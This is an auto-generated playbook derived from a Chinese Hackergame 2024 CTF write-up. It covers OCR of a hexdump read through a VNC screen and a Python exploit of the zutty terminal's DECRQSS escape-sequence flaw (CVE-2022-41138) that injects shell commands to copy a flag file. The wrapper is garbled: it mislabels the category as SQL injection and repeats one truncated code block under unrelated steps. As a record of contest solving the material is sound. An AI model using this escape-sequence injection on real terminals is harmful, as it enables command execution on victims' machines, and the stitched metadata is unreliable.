# updateing

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E99D9F23656EC6E1`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/updateing/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/updateing/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

社畜第三年参加 Hackergame，第一次写 write up，不足之处请大家不吝赐教~ WARNING：第一天的精神状态很神秘，所以当天解题思路和手法比较奇妙，请坐和放宽。

## Concept

社畜第三年参加 Hackergame，第一次写 write up，不足之处请大家不吝赐教~ WARNING：第一天的精神状态很神秘，所以当天解题思路和手法比较奇妙，请坐和放宽。

## Objective

Reproduce the documented solution for updateing and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 最终操作 | 解题过程
- 最终操作 | 解题过程 (command 2)
- 最终操作 | 解题过程 (command 3)
- 最终操作

## Tools

python, objdump, strings, file, binwalk, strace, git, docker

## Phases

### analysis: 最终操作 | 解题过程

1. 计划是用 hexdump -C /secret | more + 录屏做 OCR，计算知需要按 900 多次空格。同时看到了分辨率可以改，但是因为 900 次还在时间限制内，默认大小录屏也更精准，所以不想改了。 2. 计算一下 VNC 帧率，大概能有 15fps 以上，于是找 ChatGPT 编写 AutoHotkey 脚本每隔 110ms 按一次空格，按 920 次，大概 2 分钟左右完成。视卡顿情况调整间隔。 4. 问 ChatGPT 如何给视频里的每一帧做 OCR，得到结果用 Tesseract。结合前文函数跳过重复帧，开始做 OCR，但是 LSTM 的结果很差，O01l 不分都是小事了，竟然还能把一个 1 识别成 1l 两位，完全不敢用 5. 结合 matchTemplate()，想到一个办法： 1. 手动测量画面上每个十六进制字母的位置（画出行列网格） 2. 预先截取 0-9a-f 十六个字符的图片 3. 对画面上每个十六进制字母的位置，matchTemplate({0-9a-f}.png) 重复十六次，找出相似度最高的那个字符图片，记为结果 6. 实测以上方法效果极佳

Documented artifact:
; Wait for 5 seconds （等待录屏启动、鼠标移开）
Sleep 5000

; Loop 920 times to press the Space key
Loop 920
{
    Send "{Space}"
    Sleep 110
}

**Expected:** import cv2
from os import listdir, getpid
from os.path import isfile
from multiprocessing import Process

area_y = [ # 手动测量的每行起始位置
	0,
	27,
	58,
	89,
	120,
	151,
	182,
	212,
	243,
	274,
	304,
	335,
	366,
	396,
	427,
	458,
	488,
	519,
	550,
	580,
	611,
	641,
	673,
	702,
	734,
	764,
	795,
	825,
	856,
	887,
	918,
	948,
	978,
	1009,
	1040,
	1069
]

area_x = [ # 手动测量的每行每块字符起止、分隔位置
	[0, 17, 33, 50, 66, 82],
	[113, 130, 147],
	[162, 179, 195],
	[211, 228, 245],
	[259, 275, 292],
	[307, 324, 341],
	[356, 372, 389],
	[404, 421, 436],
	[452, 469, 485],
	[517, 533, 550],
	[565, 582, 599],
	[613, 631, 647],
	[661, 679, 694],
	[710, 728, 744],
	[759, 775, 792],
	[807, 824, 840],
	[856, 873, 889]
]

SYMS = {}

for i in range(0, 0x10):
	SYMS[i] = cv2.imread(f"syms/{i:x}.png")

l = listdir("frames2")

def analyze_file_list(l):
	print(f"{getpid()} Process with {len(l)} pictures started")
	for entry in l:
		full_entry = f"frames2/{entry}"
		if not isfile(full_entry):
			continue

		print(full_entry)

### analysis: 最终操作 | 解题过程 (command 2)

1. 计划是用 hexdump -C /secret | more + 录屏做 OCR，计算知需要按 900 多次空格。同时看到了分辨率可以改，但是因为 900 次还在时间限制内，默认大小录屏也更精准，所以不想改了。 2. 计算一下 VNC 帧率，大概能有 15fps 以上，于是找 ChatGPT 编写 AutoHotkey 脚本每隔 110ms 按一次空格，按 920 次，大概 2 分钟左右完成。视卡顿情况调整间隔。 4. 问 ChatGPT 如何给视频里的每一帧做 OCR，得到结果用 Tesseract。结合前文函数跳过重复帧，开始做 OCR，但是 LSTM 的结果很差，O01l 不分都是小事了，竟然还能把一个 1 识别成 1l 两位，完全不敢用 5. 结合 matchTemplate()，想到一个办法： 1. 手动测量画面上每个十六进制字母的位置（画出行列网格） 2. 预先截取 0-9a-f 十六个字符的图片 3. 对画面上每个十六进制字母的位置，matchTemplate({0-9a-f}.png) 重复十六次，找出相似度最高的那个字符图片，记为结果 6. 实测以上方法效果极佳

```python
import cv2

def analyze_video(video_path):
	# Open the video file
	cap = cv2.VideoCapture(video_path)
	frame_count = 0

	if not cap.isOpened():
		print("Error: Could not open video.")
		return

	last_frame = None
	while cap.isOpened():
		ret, frame = cap.read()

		if not ret:
			break

		if last_frame is not None:
			c = cv2.matchTemplate(last_frame, frame, cv2.TM_CCOEFF_NORMED)
			if c >= 0.95:
				#print("Too similar " + str(c) + " " + str(frame_count))
				frame_count += 1
				continue
			else:
				#print("Not similar " + str(c) + " " + str(frame_count))
				print(f"Saving frame {frame_count}")
				last_frame = frame
		else:
			last_frame = frame

		roi_frame = frame

		gray_roi = cv2.cvtColor(roi_frame, cv2.COLOR_BGR2GRAY)

		cv2.imwrite(f"frames2/{frame_count}.png", gray_roi)
		frame_count += 1

	# Release the video capture object
	cap.release()

# Usage example
video_path = "try2.mp4"
analyze_video(video_path)
```

**Expected:** import cv2
from os import listdir, getpid
from os.path import isfile
from multiprocessing import Process

area_y = [ # 手动测量的每行起始位置
	0,
	27,
	58,
	89,
	120,
	151,
	182,
	212,
	243,
	274,
	304,
	335,
	366,
	396,
	427,
	458,
	488,
	519,
	550,
	580,
	611,
	641,
	673,
	702,
	734,
	764,
	795,
	825,
	856,
	887,
	918,
	948,
	978,
	1009,
	1040,
	1069
]

area_x = [ # 手动测量的每行每块字符起止、分隔位置
	[0, 17, 33, 50, 66, 82],
	[113, 130, 147],
	[162, 179, 195],
	[211, 228, 245],
	[259, 275, 292],
	[307, 324, 341],
	[356, 372, 389],
	[404, 421, 436],
	[452, 469, 485],
	[517, 533, 550],
	[565, 582, 599],
	[613, 631, 647],
	[661, 679, 694],
	[710, 728, 744],
	[759, 775, 792],
	[807, 824, 840],
	[856, 873, 889]
]

SYMS = {}

for i in range(0, 0x10):
	SYMS[i] = cv2.imread(f"syms/{i:x}.png")

l = listdir("frames2")

def analyze_file_list(l):
	print(f"{getpid()} Process with {len(l)} pictures started")
	for entry in l:
		full_entry = f"frames2/{entry}"
		if not isfile(full_entry):
			continue

		print(full_entry)

### analysis: 最终操作 | 解题过程 (command 3)

1. 计划是用 hexdump -C /secret | more + 录屏做 OCR，计算知需要按 900 多次空格。同时看到了分辨率可以改，但是因为 900 次还在时间限制内，默认大小录屏也更精准，所以不想改了。 2. 计算一下 VNC 帧率，大概能有 15fps 以上，于是找 ChatGPT 编写 AutoHotkey 脚本每隔 110ms 按一次空格，按 920 次，大概 2 分钟左右完成。视卡顿情况调整间隔。 4. 问 ChatGPT 如何给视频里的每一帧做 OCR，得到结果用 Tesseract。结合前文函数跳过重复帧，开始做 OCR，但是 LSTM 的结果很差，O01l 不分都是小事了，竟然还能把一个 1 识别成 1l 两位，完全不敢用 5. 结合 matchTemplate()，想到一个办法： 1. 手动测量画面上每个十六进制字母的位置（画出行列网格） 2. 预先截取 0-9a-f 十六个字符的图片 3. 对画面上每个十六进制字母的位置，matchTemplate({0-9a-f}.png) 重复十六次，找出相似度最高的那个字符图片，记为结果 6. 实测以上方法效果极佳

```bash
for i in *; do h=$(head -c5 $i); echo $i $h; mv $i $h.txt;done
```

**Expected:** import cv2
from os import listdir, getpid
from os.path import isfile
from multiprocessing import Process

area_y = [ # 手动测量的每行起始位置
	0,
	27,
	58,
	89,
	120,
	151,
	182,
	212,
	243,
	274,
	304,
	335,
	366,
	396,
	427,
	458,
	488,
	519,
	550,
	580,
	611,
	641,
	673,
	702,
	734,
	764,
	795,
	825,
	856,
	887,
	918,
	948,
	978,
	1009,
	1040,
	1069
]

area_x = [ # 手动测量的每行每块字符起止、分隔位置
	[0, 17, 33, 50, 66, 82],
	[113, 130, 147],
	[162, 179, 195],
	[211, 228, 245],
	[259, 275, 292],
	[307, 324, 341],
	[356, 372, 389],
	[404, 421, 436],
	[452, 469, 485],
	[517, 533, 550],
	[565, 582, 599],
	[613, 631, 647],
	[661, 679, 694],
	[710, 728, 744],
	[759, 775, 792],
	[807, 824, 840],
	[856, 873, 889]
]

SYMS = {}

for i in range(0, 0x10):
	SYMS[i] = cv2.imread(f"syms/{i:x}.png")

l = listdir("frames2")

def analyze_file_list(l):
	print(f"{getpid()} Process with {len(l)} pictures started")
	for entry in l:
		full_entry = f"frames2/{entry}"
		if not isfile(full_entry):
			continue

		print(full_entry)

### analysis: 最终操作

1. 提示非常明显，跟终端模拟器有关。去找到题目中使用的 zutty 0.12 的代码，分析从 0.12 开始到现在的所有提交，很容易找到 Do not echo invalid input on DECRQSS (Request Status String) 这个提交，里面提及了 invoke an arbitrary command 和 CVE-2008-2383，这很可能就是我们要找的东西 2. 搜索 CVE-2008-2383，没找到啥 PoC（其实 Debian bug 就有，太急了没看到），但是搜索“CVE-2008-2383 zutty”发现 zutty 的这个问题被分配了一个新的 CVE：CVE-2022-41138. 这里面也有一个 PoC text file 3. 因为是 echo back input，所以容易想到要做的事情是先把要做的指令打出来，然后按 Ctrl-C 中止 server，再按下回车执行刚才的指令。而指令可以用 cp /flag2 /dev/shm/executable 然后在自己的脚本中 cat 出来即可，覆盖 /dev/shm/executab

```python
#!/usr/bin/python3

import socket
import time
import os

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM, 0)
s.connect(("127.0.0.1", 8000))

buf2 = bytearray([
	0x1B, 0x50, 0x24, 0x71, 0x0D, 0x03, 0x0d, 0x63, 0x70, 0x20, 0x2F, 0x66, 0x6C,
	0x61, 0x67, 0x32, 0x20, 0x2F, 0x66, 0x6C, 0x61, 0x67, 0x31, ]) + bytearray(b"; cp /flag2 /tmp/flag2; cp /flag2 /dev/shm/executable") + bytearray([0x0D,  0x0d, 0x1B,
	0x5C, 0x0d
])
# 以下可能不准确：
# 0x1B, 0x50, 0x24, 0x71 DECRQSS 指令开头
# 0x0D 回车，习惯性操作
# 0x03 Ctrl-C，退出 server
# 0x0d 回车，习惯性操作
# 后面是这条指令：
# cp /flag2 /flag1; cp /flag2 /tmp/flag2; cp /flag2 /dev/shm/executable
# 0x0D, 0x0d 回车，习惯性操作
# 0x1B, 0x5C, 0x0d DECRQSS 指令结尾

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM, 0)
s.connect(("127.0.0.1", 8000))
s.send(b"GET /" + buf2 + b" HTTP/1.1\r\n\r\n")
print(s.recv(1024))
s.close()

time.sleep(8)
os.system("cat /dev/shm/executable") # 此时自己已被替换为 flag2
```

### analysis: 解题思路

因为社畜没时间解题，很急，所以 PoC 里面到底哪部分是要执行的指令、哪部分是 DECRQSS 本身 压根没看，直接把可见文本部分全改成 cp /flag2 /flag1 试图通过 flag1 的逻辑拿到结果。然后喜闻乐见地失败了： 测试期间，还搞乱过 DECRQSS 本身的序列，以及有时候忘记 \n 会被截断，所以调试时间超乎寻常。我甚至还起了 strace 去追踪这个终端里的 bash 到底执行了什么，结果也没起到太大的帮助。最后这个 payload 完全是运气好终于凑对了😂 做题真不能急吧，不然差点到手的 flag 要飞了……

**Expected:** 00000000  1B 50 24 71 03 0D 63 70 20 2F 66 6C 61 67 32 20  .P$q..cp /flag2 
00000010  2F 66 6C 61 67 31 0D 1B 5C 0D                    /flag1..\.

### analysis: 最终操作 | 解题思路

AI 题可以不会做，送分题一定要拿到。这一问是从被和谐了的文本里还原出原本内容。先靠自己的英语水平以及本地跑题目容器的运行结果，将文本还原到如下状态（小心查找替换改了大小写）： 其实不改题目容器中的 prompt 就能还原出大部分了，将文章内容复制为 prompt 反而会越来越远。然后剩下的交给 ChatGPT 解决，AI 的事情交给 AI 做很合理吧： 我：Here is a passage written by another AI that tells a funny fictional story about a CTF activity named Hackergame. But the letters h, a, c, k, e, r, g, a, m and e are replaced with x. I need you to restore the original text. The passage is: ChatGPT：Here’s the restored passage: In the grand hall of Hackergame 2024, wher

**Expected:** In the grand hall of Hackergame 2024, where the walls are lined with screens showing the latest exploits from the cyber world, contestants gathered in a frenzy, their eyes glued to the virtual exploits. the atmosphere was electric, with the smell of fxxsxly bxxwxd xoffxx xinxlinx with the sxxnt of burnt Ethernet cables. As the first challenge was announced, a team of hackers, dressed in lab coats and carrying laptops, sprinted to the nearest server room, their faces a mix of xxxitxxxnt and determination. the (hack|game) was on, and the stxxxs wxxx xixx, with the ultimate prize being a golden trophy and the bxxxxinx xixxts to say txxy wxxx the best at xxxxxinx xodxs and hacking systems in the land of the rising sun.

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/updateing/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/updateing/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
